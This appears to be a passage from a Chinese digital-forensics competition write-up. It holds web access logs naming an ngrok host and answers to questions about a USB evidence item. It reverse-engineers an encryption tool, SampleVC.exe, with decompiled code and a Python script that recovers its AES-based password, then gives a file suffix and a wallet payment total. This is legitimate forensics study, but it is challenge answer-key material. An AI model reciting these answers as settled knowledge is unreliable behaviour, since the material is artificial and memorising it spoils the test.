::1 - - [15/Apr/2026:03:55:47 -0400] "GET /static/js/jquery.autocomplete.js HTTP/1.1" 200 25109 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:47 -0400] "GET /static/js/jquery.js HTTP/1.1" 200 92629 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:48 -0400] "GET /static/images/logo.jpg HTTP/1.1" 200 14914 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:48 -0400] "GET /upload/vod/20260415-1/3e25c86f44da010aab2ac6ab91e8536e.jpg HTTP/1.1" 404 89 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:48 -0400] "GET /upload/vod/20260415-1/83f4402e5d98fba6da18bbca0d1c42b3.jpg HTTP/1.1" 404 89 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:48 -0400] "GET /template/001tep/html/style/js/v2-2755e1b5b8.js HTTP/1.1" 200 285297 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
```

![1054f165-95.png](./images/101.webp)

```
blemish-junior-unengaged.ngrok-free.dev
```

## U 盘

### 48 U 盘检材中保存的加密程序 SampleVC.exe 的 MD5 值

```
764789dd9c095d74b6b258cf0f7568b2
```

### 49 分析 SampleVC.exe, 该程序编译的日期可能是什么?

![1054f165-80.png](./images/102.webp)

```
2026-04-17 13:53:20
```

### 50 分析 SampleVC.exe, 正确的密码是什么?

> `WinMain` 是 Windows 图形界面（GUI）应用程序的**传统入口点函数**。

![1054f165-96.png](./images/103.webp)

```c
LRESULT __fastcall sub_1400024A0(HWND hWndParent, UINT a2, WPARAM a3, LPARAM a4)
{
  struct tagPAINTSTRUCT Paint; // [rsp+60h] [rbp-68h] BYREF

  switch ( a2 )
  {
    case 1u:
      hWnd = CreateWindowExW(
               0x200u,
               L"EDIT",                         // 输入框
               &word_14000570C,
               0x50800080u,
               150,
               70,
               200,
               30,
               hWndParent,
               (HMENU)0x4E21,
               hInstance,
               0);
      qword_140008798 = CreateWindowExW(
                          0x200u,
                          L"EDIT",
                          &word_14000570C,
                          0x50800080u,
                          150,
                          100,
                          200,
                          30,
                          hWndParent,
                          (HMENU)0x4E22,
                          hInstance,
                          0);
      CreateWindowExW(
        0,
        L"BUTTON",                              // 按钮
        &word_14000571C,
        0x50000000u,
        140,
        150,
        100,
        30,
        hWndParent,
        (HMENU)0x2711,                          // 控件ID
        hInstance,
        0);
      break;
    case 2u:
      PostQuitMessage(0);
      break;
    case 0xFu:
      SendMessageW(hWnd, 0x1501u, 1u, (LPARAM)&lParam);
      SendMessageW(qword_140008798, 0x1501u, 1u, (LPARAM)&qword_140005750);
      BeginPaint(hWndParent, &Paint);
      EndPaint(hWndParent, &Paint);
      break;
    case 0x111u:                                // 点击按钮后进入
      switch ( (unsigned __int16)a3 )
      {
        case 0x68u:
          DialogBoxParamW(hInstance, (LPCWSTR)0x67, hWndParent, DialogFunc, 0);
          break;
        case 0x69u:
          DestroyWindow(hWndParent);
          break;
        case 0x2711u:                           // 控件ID
          sub_140002200();
          break;
        default:
          a2 = 273;
          return DefWindowProcW(hWndParent, a2, a3, a4);
      }
      break;
    default:
      return DefWindowProcW(hWndParent, a2, a3, a4);
  }
  return 0;
}
```

![1054f165-97.png](./images/104.webp)

```c
__int64 sub_140002200()
{
  ...
  SendMessageW(hWnd, 0xDu, 0x200u, (LPARAM)lParam);
  SendMessageW(qword_140008798, 0xDu, 0x40u, (LPARAM)v15);
  v0 = -1;
  do
    ++v0;
  while ( lParam[v0] );
  if ( !v0 || v0 > 0xFF )                       // 限制 lParam 长度为 0xFF = 256 字节
  {
    v2 = &word_1400056A8;
    goto LABEL_19;
  }
  v1 = -1;
  do
    ++v1;
  while ( *((_WORD *)v15 + v1) );
  if ( v1 != 16 )
  {
    v2 = (const WCHAR *)&unk_1400056B8;
LABEL_19:
    MessageBoxW(0, v2, &word_14000569C, 0);
    return 0;
  }
  v3 = 0;
  v4 = v15;
  do
  {
    if ( (unsigned __int16)(*(_WORD *)v4 - 32) > 0x5Eu )// 限制 qword_140008798 中的每个字节介于 0x20 与 0x5E 之间, 即可见 ASCII 字符
    {
      v2 = (const WCHAR *)&unk_1400056C8;
      goto LABEL_19;
    }
    ++v3;
    v4 = (LPARAM *)((char *)v4 + 2);
  }
  while ( (unsigned __int64)v3 < 0x10 );
  lpMultiByteStr = (CHAR *)operator new(0x10u);
  WideCharToMultiByte(0xFDE9u, 0, (LPCWCH)v15, -1, lpMultiByteStr, 16, 0, 0);
  v8[0] = 0x67452301;                           // 初始化 AES 密钥 0x0123456789ABCDEF0123456789ABCDEF
  v8[1] = 0xEFCDAB89;
  v25 = 0;
  *(_OWORD *)Str2 = 0;
  v8[2] = 0x67452301;
  v20 = 0;
  v8[3] = 0xEFCDAB89;
  v21 = 0;
  v9 = 0;
  v22 = 0;
  v23 = 0;
  v24 = 0;
  v6 = operator new(0x11u);
  *v6 = *(_OWORD *)lpMultiByteStr;
  sub_140001230(Str2, v6, v8);                  // AES加密
  *(_DWORD *)Str1 = 0xAC77B9AF;                 // 密文
  v11 = 0xCD62A24;
  v12 = 0xAD6124F4;
  v13 = 0x4951CA72;
  v14 = 0;
  if ( !strncmp(Str1, Str2, 0x10u) )
  {
    if ( (unsigned int)sub_140001CF0(lParam, lpMultiByteStr) == 1 )
      MessageBoxW(0, &Text, &Caption, 0);
    else
      MessageBoxW(0, &word_1400056F0, &Caption, 0);
  }
  else
  {
    MessageBoxW(0, &word_140005700, &word_14000569C, 0);
  }
  return 0;
}
```

- 追踪自定义疑似 AES 加密函数：有对明文进行处理

```c
if ( dword_140008090 < 6 )
{
  do
  {
    a2[v12] ^= 2 * v12 + v12 + 127;           // a2[i]^=3i+127
    ++v12;
  }
  while ( v12 < 0x10 );
}
```

- 逆向，西电师傅的脚本，cyberchef 估计 padding 的问题成功不了

```python
from Crypto.Cipher import AES

ciphertext = bytes([0xAF,0xB9,0x77,0xAC,0x24,0x2A,0xD6,0x0C,
                    0xF4,0x24,0x61,0xAD,0x72,0xCA,0x51,0x49])

key = bytes([0x01,0x23,0x45,0x67,0x89,0xAB,0xCD,0xEF,
            0x01,0x23,0x45,0x67,0x89,0xAB,0xCD,0xEF])

cipher = AES.new(key, AES.MODE_ECB)
decrypted = cipher.decrypt(ciphertext)
password = bytes([decrypted[i] ^ (3*i + 0x7F) for i in range(16)])
print(password)
```

```
PleaseRunAsAdmin
```

### 51 利用 SampleVC.exe 解密 U 盘中被加密的文件, 解密后的文件后缀是什么?

![1054f165-99.png](./images/105.webp)

![1054f165-98.png](./images/106.webp)

![1054f165-100.png](./images/107.webp)

- 阻止删除成功

```
vhd
```

### 52 找到被加密的交易记录, 统计李安弘虚拟币收款地址钱包总收款金额

- ctrl+shift+L 筛选收款

![1054f165-101.png](./images/108.webp)

```
186,948.09
```
